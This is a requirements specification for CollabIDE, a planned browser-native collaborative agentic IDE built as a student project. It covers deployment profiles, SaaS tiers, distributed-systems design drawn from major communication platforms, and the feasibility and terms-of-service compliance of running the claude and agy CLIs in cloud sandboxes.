# CollabIDE — Phase 2 Exhaustive System Design Requirements (SRS v3.2)
**Project:** CollabIDE (Commercial Multi-Tier & Self-Hostable Browser-Native Agentic IDE, Real-Time Communication Platform & 100k Concurrency Distributed System)  
**Track:** Final Year Project (FYP), Production SaaS Cloud IDE & High-Scale Distributed Systems Architecture  
**Degree:** Bachelor of Software Engineering (BSE) — Bahria University Karachi Campus  
**Standard Compliance:** ISO/IEC/IEEE 29148:2018 (Systems and Software Engineering — Life Cycle Processes — Requirements Engineering)  
**Revision:** v3.2 (Multi-Tier Commercial SaaS + Open-Core Self-Hosted + Mobile Mission Control PWA Companion)  
**Baseline Compatibility:** Extends Phase 1 SRS v1.2 (`FR-01`–`FR-57`, `NFR-01`–`NFR-55`) and supersedes Phase 2 SRS v2.0–v3.1 while explicitly evolving Phase 1 `BR-02`, `BR-05`, and `SC-03` for commercial multi-tier production software development.

### Revision History

| Version | Date | Author | Summary of Changes |
| :--- | :--- | :--- | :--- |
| **1.2** | July 2026 | CollabIDE Team | Phase 1 Baseline: Auth/JWT rotation, Rooms, RBAC/Room Leader, Yjs CRDT, Monaco single-file, Judge0 execution, Mesh WebRTC voice (`FR-01`–`FR-57`, `NFR-01`–`NFR-55`). |
| **2.0** | October 2026 | System Architect | Phase 2 Distributed Scale Baseline: Dual-profile deployment (Hetzner Demo + AWS EKS 100k Benchmark), RS256 tickets, Envoy ring-hashing, binary Yjs, PTY terminal, LSP, Git UI, Port Preview (`SDR-01`–`SDR-05`, `FR-58`–`FR-62`, `NFR-56`, `NFR-58`–`NFR-62`). |
| **3.0** | December 2026 | Principal Systems Architect | Complete architectural elevation into a **full-blown browser-native Agentic IDE**: full VS Code workbench parity (`FR-58`–`FR-69`), exhaustive Antigravity IDE + Antigravity 2.0 + Claude Code feature parity (`FR-70`–`FR-88`), technical & legal feasibility architecture for running unmodified `claude` CLI and `agy` CLI in the browser, hyperscale communication upgrades learned from Google Meet, Discord, and WhatsApp (`SDR-06`–`SDR-14`, `NFR-57`, `NFR-63`–`NFR-74`), Ghost-Key zero-exposure credential proxy, CRDT-to-POSIX reconciliation bridge, and complete 100k capacity/cost modeling. |
| **3.1** | December 2026 | Principal Systems Architect | **Commercial Multi-Tier SaaS + Open-Core Architecture:** Relaxes Phase 1 teaching-only / zero-paid-services constraints (`BR-02`, `BR-05`, `SC-03`) for CollabIDE Cloud SaaS while preserving a self-hostable Community/FYP edition. Introduces Free / Pro / Team / Enterprise tiers, Managed Commercial AI Gateway with double-entry atomic credit ledger (`SDR-15`, `FR-89`), Hybrid Local Workstation Companion Tunnel `collabide-tunnel` (`SDR-16`, `FR-90`), Tier-Isolated Compute Pools & Entitlement Metering (`SDR-17`, `FR-91`), Anti-Abuse/Noisy-Neighbor NFRs (`NFR-75`–`NFR-76`), and full SaaS unit economics (`Section 10.4`). |
| **3.2** | December 2026 | Principal Systems Architect | **Mobile & Tablet Mission Control Companion (`FR-92`, `NFR-77`):** Adds a touch-first responsive Mobile Mission Control & Inbox web/PWA surface (360px–1023px) with VAPID Web Push alerts, 1-tap `Proceed` / tool approval cards, voice dictation, unified diff review, WebAuthn biometric approval gate, and touch-enabled Chromium Browser Subagent handoff so developers can launch and steer cloud VM agents from their phone while away from their desktop. |

---

## 1. Document Overview & Executive Strategy

### 1.1 Strategic Objective
This Software Requirements Specification (SRS v3.0) defines the complete, implementation-ready engineering blueprint to transform CollabIDE from its Phase 1 collaborative editor prototype (`collab-ide/` Node.js + Express + MongoDB + Yjs + Socket.IO + Judge0; `frontend/` React 19 + Monaco) into a **production-grade, zero-install, browser-native Agentic IDE and hyperscale collaborative engineering platform**.

Specifically, Phase 2 v3.0 accomplishes **four simultaneous engineering missions**:

1. **Full-Blown Browser-Native IDE Parity (VS Code Grade):** Replace the single-file prototype editor with a multi-root, split-pane workbench supporting virtualized 100k-file monorepos, Piece Tree large-file editing, Language Server Protocol (LSP), Debug Adapter Protocol (DAP), ripgrep global search, full visual Git/merge tooling, persistent WebGL2 terminals, live port-forwarded app previews, and OpenVSX extension hosting across isolated Web Worker and Remote Sandbox runtimes.
2. **Complete Agentic IDE Parity (Google Antigravity IDE + Antigravity 2.0 + Claude Code Grade):** Implement every agentic surface and capability natively in the browser — passive Tab/Supercomplete/Tab-to-Jump/Tab-to-Import, inline command (`Ctrl/Cmd+I`) & diff overlays, collaborative Sidebar Agent/Planning mode, Mission Control (Agent Manager) for parallel multi-workspace orchestration, structured Artifacts with human-in-the-loop inline comments and `Proceed` gates, an autonomous Browser Subagent powered by Chrome DevTools Protocol (CDP) with live visual streaming and human CAPTCHA/login handoff, dynamic Subagents (`inherit | share | branch`), Multi-Agent Swarms (`/swarm`), programmatic DAG Workflows (`run_workflow`), Skills, hierarchical Rules, Lifecycle Hooks, Plugins/Marketplace, MCP (Stdio + Streamable HTTP) + MCP Apps, Scheduled Cron/Sidecars, Checkpoints/Rewind, Knowledge Items, and strict OS-level sandboxing + permission policies.
3. **Browser-Native Execution of Unmodified `claude` CLI (Claude Code) & `agy` CLI (Antigravity CLI):** Architect a hybrid **Browser Workbench + Cloud MicroVM/Container Workspace Sandbox** capable of running unmodified `claude` and `agy` binaries in three integrated modes (interactive `xterm.js` PTY TUI, headless structured `stream-json` / Agent Client Protocol (ACP) bridged into native IDE UI panels, and programmatic SDK orchestration), backed by a **Zero-Exposure "Ghost-Key" Egress Credential Proxy** and a **Bi-Directional CRDT-to-POSIX Sync Bridge (`vfs-crdt-bridge`)**, while strictly respecting Anthropic and Google Terms of Service and preserving an open-source, provider-agnostic native agent fallback (`BR-05`).
4. **Hyperscale Communication & 100k Concurrent User Simulation (Google Meet, Discord & WhatsApp Grade):** Upgrade the real-time backbone from single-node P2P Mesh + basic Socket.IO to an enterprise distributed engine engineered to simulate and sustain **100,000 concurrent stateful WebSocket collaborators** at **P99 synchronization latency < 50ms**, paired with a cascaded WebRTC SFU media plane (Simulcast/SVC, GCC congestion control, SFrame/MLS E2EE), Discord-grade partitioned messaging with Snowflake IDs and Request Coalescing, and WhatsApp-grade 4-state store-and-forward delivery receipts.

### 1.2 Dual-Profile Single-Codebase Deployment Model
To satisfy both **zero-budget/low-budget academic FYP defense** and **100,000-user distributed systems benchmarking** without maintaining forked codebases, every service in CollabIDE compiles and runs from one codebase parameterized by `DEPLOYMENT_PROFILE`:

| Dimension | Profile A — FYP Demo & Local Dev (`demo`) | Profile B — 100k Hyperscale Benchmark & Cloud Prod (`benchmark` / `prod`) |
| :--- | :--- | :--- |
| **Target Host** | Single Linux VM (Hetzner CPX31: 4 vCPU, 8GB RAM, ~\$15/mo) or Developer Laptop | AWS EKS v1.29+ Cluster across 3 AZs (10–14 Spot EC2 nodes: `c6i.xlarge` / `c6a.xlarge` + optional bare-metal `c6i.metal` for Firecracker) |
| **Orchestration** | Single `deploy/docker-compose.demo.yml` | Helm Charts + KEDA / Kubernetes HPA + Karpenter Spot NodePools |
| **Ingress & Routing** | 1 Envoy Proxy container (TLS 1.3 + WebSocket upgrade + preview proxy) | AWS NLB (Layer 4 TCP pass-through) -> 4–6 Envoy Proxy Fleet replicas with Consistent Ring-Hash (`minimum_ring_size: 65536`) |
| **Realtime Sync Tier** | 1 Realtime Node (`node --max-old-space-size=1024`) | 40 Realtime Pods (~2,500 stateful WSS conns/pod, 1 vCPU / 1 GiB limit each) = **100,000 concurrent users** |
| **State & Messaging Store** | Local Redis 7 + Local MongoDB 7 | Sharded Redis Cluster / DragonflyDB (off-hot-path) + MongoDB Atlas / ScyllaDB (partitioned `(roomId, timeBucket)`) + S3/R2 snapshots |
| **Media Plane (Voice/Video/Screen)** | Single self-hosted LiveKit / MediaSoup SFU container + Coturn | Cascaded Multi-AZ LiveKit / MediaSoup SFU fleet + Anycast Coturn (UDP + TCP/TLS 443 relay) |
| **Workspace & CLI Agent Sandbox** | Hardened Docker container (`--runtime=runsc` gVisor or seccomp+AppArmor+`bwrap` cgroup v2) | **Firecracker MicroVM Warm Pool** (Kata Containers / custom Firecracker orchestrator on KVM nodes; <150ms snapshot boot; S3 auto-hibernate) |
| **Headless Browser Subagent** | 1–2 pooled Chromium CDP containers (`--disable-dev-shm-usage`, seccomp) | Autoscaled isolated Chromium CDP microVM/container pool with WebRTC/MJPEG live view stream |
| **Memory / Cost Envelope** | **Core Demo:** < 3.5GB RAM; **Full Agentic Demo (w/ LSP + Chromium + CLI):** < 7.2GB RAM | **100k WebSocket Benchmark (1 hr on AWS Spot):** **< \$5.00 USD**; Active MicroVM compute billed/scaled independently on demand |

### 1.3 Scope Governance: Required Core vs. Optional Scale Extensions
To prevent scope creep while maintaining full architectural rigor, every requirement in this specification is classified into one of three delivery tiers:
* **Tier 1 — Mandatory Core (`CORE`):** Required for a complete, defense-ready Browser-Native Agentic IDE under Profile A (full VS Code workbench, Antigravity IDE/2.0 parity, `claude`/`agy` CLI execution, Ghost-Key proxy, CRDT-POSIX bridge, Local Companion Tunnel, single-node SFU, Control/Data plane split).
* **Tier 2 — 100k Benchmark & Commercial Cloud Scale (`SCALE-100K` / `SAAS`):** Required to execute the 100,000 concurrent user simulation and operate CollabIDE Cloud as a commercial multi-tier SaaS under Profile B (NLB + Envoy ring-hashing, 40 Realtime pods, C100K kernel tuning, Request Coalescing, ScyllaDB/sharded persistence, Managed Commercial AI Gateway, Double-Entry Credit Ledger, Tier-Isolated Compute Pools, Stripe billing webhooks, distributed k6 load harness, Grafana telemetry).
* **Tier 3 — Enterprise Hardening & Fleet Extensions (`ENTERPRISE`):** Multi-region cascaded SFUs, Firecracker bare-metal KVM warm pools, BYOC (Bring Your Own Cloud) VPC deployment, optional GPU MicroVMs, MLS/DAVE hardware-verified E2EE, Zero-Data-Retention (ZDR) LLM routing, and multi-tenant SAML/OIDC org fail-closed policy enforcement.

### 1.4 Product Evolution: Phase 1 Business Requirement Revisions & Multi-Tier SaaS Matrix
Phase 1 (`CollabIDE-Requirements.md` v1.2) was scoped primarily around academic classrooms with a strict zero-paid-services rule (`BR-02`, `BR-05`, `SC-03`). Because CollabIDE Phase 2 targets **full-scale professional software engineering** alongside academic utility, SRS v3.1 explicitly adopts an **Open-Core + Commercial Multi-Tier SaaS** architecture:

| Phase 1 Requirement | Phase 1 Original Constraint | Phase 2 v3.1 Architectural Evolution |
| :--- | :--- | :--- |
| **`BR-02` (Academic Utility)** | Focused on university labs, pair programming, and supervised exams. | **Expanded:** Full-lifecycle production software engineering (full-stack apps, monorepos, microservices, DevOps, AI-assisted delivery) **plus** academic/classroom governance (Room Leader & Exam Mode preserved as first-class features). |
| **`BR-05` & `SC-03` (Zero Paid Services / Open-Source)** | Prohibited all paid APIs or SaaS dependencies across the platform. | **Dual-Edition Split:** **Edition 1 (Community / FYP Self-Hosted — Profile A)** remains 100% open-source, self-hostable, and functional at \$0 SaaS fees (using BYOK or local Ollama/vLLM). **Edition 2 (CollabIDE Cloud SaaS — Profile B)** leverages managed commercial LLM API agreements, Firecracker cloud infrastructure, managed SFU/TURN, and Stripe usage billing across sustainable Free/Pro/Team/Enterprise tiers. |
| **`FR-45`–`FR-53` (Audio-Only Mesh)** | Audio-only P2P WebRTC mesh; video and screen sharing out of scope. | **Superseded:** Upgraded to Google Meet / Discord-grade **WebRTC SFU** supporting audio, optional Simulcast/SVC webcam video, and 1080p high-detail code screen sharing with optional SFrame/MLS E2EE (`SDR-07`, `FR-68`). |

#### Multi-Tier Product & Infrastructure Allocation Matrix

| Capability | Free (`Starter / Edu`) | Pro (`Solo Dev`, ~\$20/mo) | Team (`Eng Teams`, ~\$45/seat/mo) | Enterprise / Campus (`Custom / BYOC`) |
| :--- | :--- | :--- | :--- | :--- |
| **Cloud Compute Tier** | `free-burstable-pool` (Docker + gVisor: 1 vCPU, 1–2 GB RAM, 2 GB disk, 10-min hibernate, 30 hrs/mo) | `pro-warm-pool` (**Firecracker MicroVM**: 2–4 vCPU, 4–8 GB RAM, 25 GB CoW NVMe, 30-min hibernate, <150ms resume) | `team-dedicated-pool` (**Firecracker MicroVM**: 4–8 vCPU, 8–16 GB RAM, 50 GB NVMe, warm persistent caches) | Dedicated VPC / BYOC KVM Pool (up to 32 vCPU, 64 GB RAM + optional GPU MicroVMs for local vLLM/ML) |
| **Local Companion Tunnel (`SDR-16`)** | **Unlimited (\$0 cloud VM cost)** — bind browser IDE to user's own laptop/GPU workstation | Unlimited (cloud + local hybrid workspaces) | Unlimited + team private intranet tunnels | Unlimited + mTLS corporate bastion integration |
| **AI Agent & CLI Access (`claude`, `agy`, Native)** | Small monthly Managed fast-tier credits (Tab + starter Agent turns) + **Unlimited BYOK** (Ghost-Key Proxy) + Personal Local Tunnel CLI | **Managed AI Gateway** (included monthly credit pool across Gemini/Claude/OpenAI via commercial APIs) + **BYOK overflow** + Native `claude`/`agy` VM execution | Pooled Team AI Credits + per-seat spend caps + Team-Shared Skills/Rules/Plugins/MCP Catalog + BYOK / Bedrock / Vertex | Dedicated **Zero-Data-Retention (ZDR)** Enterprise LLM routing (Vertex/Bedrock/Anthropic ZDR) + Org Fail-Closed Hooks |
| **Multi-Agent & Browser Automation** | Sidebar Chat, Inline `Ctrl+I`, 1 Subagent, lightweight Preview | Full Mission Control, Chromium CDP Browser Subagent, Subagents (`inherit\|share\|branch`), `/swarm` (up to 4 workers), Cron/Sidecars | Unlimited `/swarm` (up to 16 workers), shared Artifact/PR review pipelines, persistent team Sidecars | Custom concurrency ceilings, org-wide workflow library, full immutable tool audit log |
| **Collaboration, Media & Security** | Unlimited Yjs rooms (up to 5 active editors), SFU Audio (up to 6 peers), 7-day checkpoints | Unlimited collaborators, SFU Audio + 720p Video + 1080p Code Screen Share (up to 15 peers), 30-day checkpoints | SFU Huddles up to 50 peers, **SFrame/MLS E2EE** media + optional Signal Sender Keys chat, 90-day audit logs | Cascaded Multi-Region SFU (up to 500 peers), SAML/OIDC/SCIM SSO, Exam/Locked-Lab Mode, SOC2/GDPR 365-day audit |

---

## 2. Architectural Synthesis: Engineering Lessons from World-Class Systems

CollabIDE v3.0 does not invent ad-hoc distributed algorithms. Every subsystem directly adapts battle-tested patterns proven at billions-of-users scale across the world's six leading communication and IDE platforms:

| Reference Platform | Core Production Mechanism Studied | Bottleneck It Solves | Direct Adaptation in CollabIDE v3.0 | Traceability |
| :--- | :--- | :--- | :--- | :--- |
| **Google Meet** | **Cascaded WebRTC SFU** (Selective Forwarding Unit) replacing P2P Mesh | Mesh WebRTC requires $N-1$ encrypted uplinks per client ($O(N^2)$ total streams), collapsing above 5–6 participants. | Replace Phase 1 mesh (`socket/voice.js`) with a self-hosted **LiveKit / MediaSoup SFU**; clients publish once ($O(1)$ uplink) and subscribe selectively. | `SDR-07`, `FR-68`, `NFR-63` |
| **Google Meet** | **Simulcast (3 spatial layers) + AV1/VP9 SVC + Opus DTX/FEC + GCC/TWCC** | Heterogeneous student/developer bandwidths (4G mobile hotspot vs. fiber) cause call freezes if a single high-bitrate stream is forced on all receivers. | SFU subscribes receivers to the highest spatial/temporal layer sustainable under **Google Congestion Control (GCC)** via RTCP Transport-Wide CC; Opus DTX silences idle frames (saving ~60% audio bandwidth) and FEC repairs up to 15% packet loss. | `SDR-07`, `NFR-63` |
| **Google Meet** | **Dominant Speaker Routing (Last-N) + SFrame E2EE (WebRTC Encoded Transform)** | Forwarding 50 video/audio tracks saturates client CPU/downlink; server-terminated DTLS-SRTP exposes media plaintext to the SFU. | Forward only top-3 active audio speakers + visible grid video tiles; apply **SFrame** frame-level encryption before RTP packetization so SFU inspects routing headers without reading media payloads. | `SDR-07`, `NFR-70` |
| **Discord** | **Actor-Per-Guild Deterministic Ownership** (Elixir/BEAM Guild processes) | Broadcasting every keystroke or chat message across all pods via Redis Pub/Sub creates an $O(P \times R)$ fan-out storm saturating Redis single-threaded CPU. | Envoy **Consistent Ring-Hash** routes all collaborators of `?roomId=X` to one **Owner Realtime Pod**; Yjs edits and room chat fan out purely in local RAM with zero Redis keystroke traffic. | `SDR-02`, `SDR-09` |
| **Discord** | **ScyllaDB Partitioning `(channel_id, bucket)` + Rust Request Coalescing (Singleflight)** | Unbounded chat/history partitions create hot shards and GC pauses; 2,000 users opening a popular room simultaneously trigger a database read stampede. | Partition chat & audit logs by `(roomId, 10-day timeBucket)` with **64-bit Snowflake IDs**; wrap all cold snapshot/history reads in an in-memory **Singleflight Request Coalescer** so $N$ simultaneous fetches execute **1** upstream DB query. | `SDR-08`, `NFR-59`, `NFR-64` |
| **Discord** | **Compact Read-States + Gateway Compression & Slow-Consumer Shedding + DAVE (MLS RFC 9420)** | Tracking unread badges for 100k users across thousands of rooms explodes DB writes; slow clients bloat server socket queues; pairwise E2EE keys fail in large voice rooms. | Store per-user `(roomId, lastReadSnowflake, mentionCount)` in Redis hash + lazy DB flush; shed droppable awareness/cursor frames when `socket.bufferedAmount > 64KB`; use **MLS tree-based group key agreement** ($O(\log N)$ rekeying) for E2EE voice/screen sessions. | `SDR-07`, `SDR-08`, `NFR-58`, `NFR-70` |
| **WhatsApp** | **Ultra-Dense Connection Processes + C100K Kernel Tuning** (Erlang/BEAM philosophy) | Default OS TCP buffers (64KB+) and per-socket framework abstractions consume 2–5MB/socket, limiting servers to a few thousand users. | Raw `ws` binary framing (no Socket.IO polling overhead on the CRDT hot path), `perMessageDeflate: false`, tuned Linux `tcp_rmem`/`tcp_wmem` (`4K/16K/128K`), targeting **< 180KB RSS per idle socket** (~2,500 sockets/pod under 450MB RSS). | `SDR-04`, `NFR-58`, `NFR-60` |
| **WhatsApp** | **4-State Store-and-Forward Delivery Pipeline + Signal Sender Keys + Delta Resync** | Disconnected clients lose messages or re-download megabytes of history on reconnect; naive $O(N)$ pairwise group E2EE kills client battery/CPU. | Idempotent `clientMsgId` deduplication with `SENT -> SERVER_ACK -> DELIVERED -> READ` state machine, offline Redis/DB cursor queues, optional **Signal Sender Keys** ($O(1)$ symmetric group encryption), and delta-only state-vector / Snowflake cursor catch-up. | `SDR-08`, `NFR-61`, `NFR-70` |
| **VS Code** | **Piece Tree Text Buffer + Split Extension Hosts (Web Worker & Remote Node.js) + OpenVSX** | Array-of-lines buffers OOM on 100MB files; buggy extensions freeze the UI thread; proprietary VS Marketplace forbids non-Microsoft hosting. | Monaco **Piece Tree** ($O(\log N)$ edits) + isolated **Web Worker Extension Host** (browser-safe web extensions) + **Remote Sandbox Node.js Extension Host** (full native extensions via **Eclipse OpenVSX**). | `SDR-10`, `FR-63`, `FR-66`, `NFR-57` |
| **VS Code** | **Decoupled Open Protocols: LSP, DAP, VFS (`FileSystemProvider`), Tree-sitter/TextMate WASM, xterm.js WebGL2** | Hardcoding language parsers, debuggers, and terminal renderers per language makes the IDE unmaintainable and laggy. | Multiplex **LSP** (JSON-RPC 2.0), **DAP** (debug sessions), and **VFS** over binary channels; parse syntax incrementally via **Tree-sitter/Oniguruma WASM** in browser workers; render terminals at 60 FPS with `xterm.js` WebGL2 addon + OSC 633 shell integration. | `SDR-10`, `FR-59`, `FR-60`, `FR-65`, `NFR-57` |
| **Antigravity IDE & 2.0** | **Dual Surface (Editor + Mission Control), Artifacts w/ Inline Review, Browser Subagent (CDP), Subagents/Swarms/Workflows, Customization Hierarchy** | Single-threaded chat boxes cannot coordinate parallel long-running engineering tasks, visual browser testing, or human plan verification. | Native **Editor + Mission Control** switcher, structured **Artifacts** (Plans w/ `Proceed` gate, Walkthroughs, Mermaid, Generative UI) with inline commenting, **Chromium CDP Browser Subagent** with live view & human handoff, **Subagents (`inherit\|share\|branch`)**, **`/swarm`**, **`run_workflow`**, Rules/Skills/Hooks/Plugins/MCP/Sidecars/KIs. | `SDR-11`, `SDR-13`, `SDR-14`, `FR-70`–`FR-88` |
| **Claude Code CLI** | **Agentic CLI Harness (`stream-json`, ACP JSON-RPC 2.0, `CLAUDE.md`, Hooks, Checkpoints/Rewind, Git Worktrees, Auto-Compact, OS Sandbox)** | Developers love terminal-native autonomous agents (`claude`, `agy`), but raw TUIs lack collaborative visual diffs, inline approvals, and multi-user governance. | Execute unmodified `claude` & `agy` binaries inside isolated workspace sandboxes via BOTH raw `node-pty` TUI AND **ACP / `stream-json` adapters** driving native IDE chat/diff/approval UIs, with automatic file checkpointing (`/rewind`), context compaction (`/compact`), and Ghost-Key credential isolation. | `SDR-06`, `SDR-11`, `SDR-12`, `FR-76`, `FR-87` |

---

## 3. Technical & Legal Feasibility Research: Running `claude` CLI and `agy` CLI in a Browser-Native IDE

### 3.1 Executive Research Verdict
**Question:** *Is it technically, operationally, and legally feasible to build a browser-native IDE that runs both Anthropic's Claude Code CLI (`claude`) and Google's Antigravity CLI (`agy`) against live collaborative projects?*

**Verdict:**
* **Pure Client-Side Browser Execution (WebContainers / WASM-only): NOT FEASIBLE for true unmodified `claude` or `agy` CLI parity.**
* **Cloud-Backed Browser-Native IDE (Browser Workbench + Isolated Linux MicroVM/Container Sandbox): 100% TECHNICALLY FEASIBLE, PRODUCTION-PROVEN, AND LEGALLY COMPLIANT** when architected with User-Owned BYOK / Direct Auth and Zero-Exposure Credential Isolation.

### 3.2 Deep Technical Comparison: Why Pure WebContainers Fail vs. Why MicroVM/Container Sandboxes Succeed

| Technical Capability | Pure Browser WASM / WebContainers (e.g., StackBlitz-style) | Hardened Docker + gVisor / `bwrap` (Profile A — Demo) | Firecracker MicroVM Warm Pool (Profile B — Prod/Scale) | Impact on Running `claude` & `agy` CLIs |
| :--- | :--- | :--- | :--- | :--- |
| **Unmodified Native ELF Binaries** | **FAIL.** Cannot execute x86_64/ARM64 native binaries (`agy` ships a compiled runtime binary; Claude Code native installer, `ripgrep`, `git`, `python3`, `gcc`, `rustc`, native MCP servers). Only pure JS or WASM-recompiled tools run. | **PASS.** Full Linux ELF userspace; installs unmodified `claude` and `agy` binaries identically to a Linux workstation. | **PASS.** Full dedicated Linux kernel + rootfs; runs any binary, toolchain, Docker-in-VM, or database. | **Blocker for WebContainers:** `agy` CLI and native Claude Code / MCP binaries cannot execute in browser WASM. |
| **Real Pseudo-Terminal (PTY & Job Control)** | **PARTIAL.** Emulated JS shell lacks full POSIX `termios`, raw mode `ioctl`, `SIGWINCH`, process groups, and `tmux` persistence across tab reloads. | **PASS.** Real Linux `/dev/pts/*` via `node-pty` + optional `tmux` backing for tab-refresh persistence. | **PASS.** Full kernel PTY inside guest VM multiplexed over `vsock` -> WebSocket. | Required for full interactive `claude` / `agy` Ink/TUI rendering, Ctrl+C interrupts, and scrolling. |
| **Outbound HTTPS, Raw TCP & CORS** | **FAIL / FRAGILE.** Browser Same-Origin Policy blocks direct `fetch()` to `api.anthropic.com`, `generativelanguage.googleapis.com`, GitHub SSH, Postgres, and arbitrary MCP endpoints without a permissive CORS proxy; raw TCP/UDP sockets are forbidden. | **PASS.** Direct kernel TCP/TLS stack routed through our **Ghost-Key Egress Proxy** with strict domain allowlists. | **PASS.** Dedicated virtual NIC (`tap`/TAP+NAT) enforced by host iptables/eBPF egress firewall + Ghost-Key Proxy. | Essential for LLM streaming APIs, remote Streamable HTTP MCP servers, `git push`, and package managers. |
| **OS-Level Agent Sandboxing** | Browser tab sandbox protects host OS, but cannot run Linux namespaces, `bwrap`, `seccomp-bpf`, or nested process jails. | **PASS.** User-namespace `bwrap` + seccomp-bpf + cgroup v2 CPU/RAM/PID caps inside container (or gVisor `runsc` user-space kernel). | **GOLD STANDARD.** Hardware KVM virtualization; dedicated guest kernel eliminates shared-kernel container escape CVEs (same isolation model used by AWS Lambda, E2B, Modal, and Anthropic's hosted agent sandboxes). | Critical because autonomous CLI agents execute untrusted code and face prompt-injection RCE risks. |
| **Headless Browser Subagent (Chromium CDP)** | **FAIL.** Cannot launch a second controllable Chrome process with DevTools Protocol inside a browser tab due to same-origin iframe restrictions. | **PASS.** Dedicated isolated Chromium container reachable via CDP WebSocket on private workspace network. | **PASS.** Dedicated Chromium inside microVM or sidecar microVM streaming frames + CDP commands. | Mandatory for Antigravity Browser Subagent parity (`FR-75`). |
| **Memory & Compute Ceiling** | Browser tab WASM heap ceiling (~2–4 GB); compiling Rust/C++/Next.js + LSP + Agent crashes the tab. | Configurable per container (1–4 vCPU, 1–4 GB RAM on Profile A VM). | Configurable per MicroVM (1–8 vCPU, 1–16 GB RAM); instant snapshot pause/resume to S3/R2. | Required for real multi-language monorepos (`tsserver`, `pyright`, `rust-analyzer`) + simultaneous agents. |
| **Cold Boot Speed** | Instant (< 100ms in browser) | 300ms – 1.5s (pre-pulled image) | **50ms (Warm Pool Claim) / ~125–200ms (Memory Snapshot Restore)** | Matches browser-native "instant open" UX expectations. |

> **Architectural Decision (ADR-01 — Hybrid Browser-Native Execution Model):** CollabIDE delivers a **100% zero-install browser experience** to the end user (nothing installed on the user's laptop; works on Chromebooks, tablets, Windows, macOS, Linux) while executing workspace toolchains, LSPs, DAPs, PTYs, Chromium CDP, `claude` CLI, and `agy` CLI inside an **off-hot-path Linux Workspace Sandbox** (Docker+gVisor/seccomp on Profile A; Firecracker MicroVM Warm Pool on Profile B). Pure client-side WebAssembly is selectively leveraged *only* where it excels: Monaco Piece Tree editing, Tree-sitter/Oniguruma syntax parsing, Yjs CRDT merging, SFrame media cryptography, and lightweight Web Worker IDE extensions.

### 3.3 The Four Seamless Agent Execution Modes Inside CollabIDE
Inside each workspace sandbox runs a lightweight supervisor daemon (`collab-agentd`, written in Rust or Node.js/TypeScript) that exposes **four interoperable modes** for running `claude`, `agy`, and open-source models:

1. **Mode 1 — Raw Interactive CLI Terminal (Native TUI over PTY):**
   * The user opens an `xterm.js` WebGL2 terminal tab in the IDE and runs `claude` or `agy` directly.
   * `node-pty` streams raw ANSI/UTF-8 bytes over binary WebSocket Channel `0x04`; `pty.resize(cols, rows)` tracks split-pane resizing; a 100KB circular scrollback ring-buffer replays on browser reload.
   * Any file edits made by `claude` or `agy` are intercepted in <50ms by `vfs-crdt-bridge` (`SDR-06`) and projected live as collaborative edits into Monaco for every room participant!
2. **Mode 2 — Structured Headless Bridge (`stream-json` & Agent Client Protocol — ACP):**
   * Instead of confining CLI agents to a terminal box, `collab-agentd` spawns:
     * **Claude Code Headless Stream:** `claude -p --input-format stream-json --output-format stream-json --include-partial-messages --resume <sessionId>` (NDJSON events: `system`, `assistant`, `content_block_start`, `text_delta`, `tool_use`, `tool_result`, `result`), OR via an **ACP (Agent Client Protocol, Apache 2.0 JSON-RPC 2.0)** adapter.
     * **Antigravity CLI Headless / ACP Bridge:** `agy` invoked via ACP JSON-RPC 2.0 or `agy -p` headless execution / `agy` session stream.
   * `collab-agentd` normalizes both protocols into CollabIDE's canonical **Unified Agent Event Envelope** (Channel `0x07`), rendering CLI tool calls, thinking deltas, inline Monaco diff hunks, permission approval cards (`session/request_permission`), token/cost meters, and Artifacts directly inside the Antigravity-grade IDE Sidebar and Mission Control!
3. **Mode 3 — Programmatic SDK Orchestration (`google-antigravity` & `@anthropic-ai/claude-agent-sdk`):**
   * Inside the workspace sandbox, multi-agent DAG workflows (`run_workflow`, `/swarm`) can programmatically lease agents via the Antigravity Python SDK (`from google.antigravity import Agent, LocalAgentConfig`) or Claude Agent SDK, streaming `.thoughts` and `.tool_calls` directly into the Mission Control auxiliary pane.
4. **Mode 4 — Native Open-Source Provider-Agnostic Agent Core (Self-Hosted & Commercial Portability):**
   * Preserving self-hostability for the Community/FYP Edition while powering zero-lock-in routing for CollabIDE Cloud SaaS, CollabIDE ships its own open-source **Native Agent Orchestrator** implementing the entire Antigravity + Claude Code feature set (Artifacts, Planning, Browser Subagent, Subagents, Swarms, Hooks, Skills, Rules, MCP, Checkpoints) over standard LLM APIs — routing seamlessly through **CollabIDE's Managed Commercial AI Gateway** (for paid/free-credit SaaS tiers), **BYOK APIs** (Gemini, Anthropic, OpenAI, OpenRouter, AWS Bedrock, Google Vertex AI), or **self-hosted Ollama / vLLM** at \$0 API cost.

### 3.4 Legal, Terms-of-Service & Credential Compliance Architecture (Non-Negotiable Guardrails)
Hosting proprietary CLIs and multi-tier commercial AI workloads in a browser IDE introduces strict legal and security boundaries verified against 2025–2026 platform policies:

1. **Zero Consumer-Subscription Pooling or Scraping (Hard Legal Boundary):**
   * Anthropic's Commercial Terms explicitly prohibit third-party hosted products from pooling, reselling, or extracting consumer subscription OAuth quotas (Claude Pro/Max) across third-party apps or custom wrappers, and server-side checks actively reject consumer OAuth tokens presented from unauthorized third-party relays.
   * Similarly, Google Antigravity Remote Agents are gated to personal Google AI Pro/Ultra accounts and are subject to Google account ToS.
   * **CollabIDE Compliance Enforcement (Four Authorized Execution Paths):**
     * CollabIDE **NEVER** shares a platform-owned consumer subscription across users, **NEVER** modifies or patches the `claude` or `agy` binaries, and **NEVER** scrapes or intermediates consumer subscription quotas.
     * **Authorized Path A1 (CollabIDE Cloud Managed Commercial AI Gateway — Paid & Free-Credit SaaS Tiers, `SDR-15`):** On CollabIDE Cloud SaaS, Pro/Team/Enterprise (and starter Free-tier credit) users get zero-config access to Claude, Gemini, and OpenAI models — including powering unmodified `claude` CLI (via commercial Anthropic API / AWS Bedrock / Google Vertex AI) and `NativeAgentCore` — billed transparently through CollabIDE's **official commercial developer/enterprise API agreements** and metered via an atomic double-entry credit ledger.
     * **Authorized Path A2 (BYOK Developer/Cloud APIs — All Tiers & Self-Hosted):** Users supply their own `ANTHROPIC_API_KEY`, `GEMINI_API_KEY`, `OPENAI_API_KEY`, AWS Bedrock credentials, Google Vertex AI credentials, or self-hosted Ollama/vLLM endpoint. Credentials are stored encrypted via KMS envelope encryption (AES-256-GCM) and injected exclusively via the out-of-sandbox **Ghost-Key Egress Proxy** (`SDR-12`).
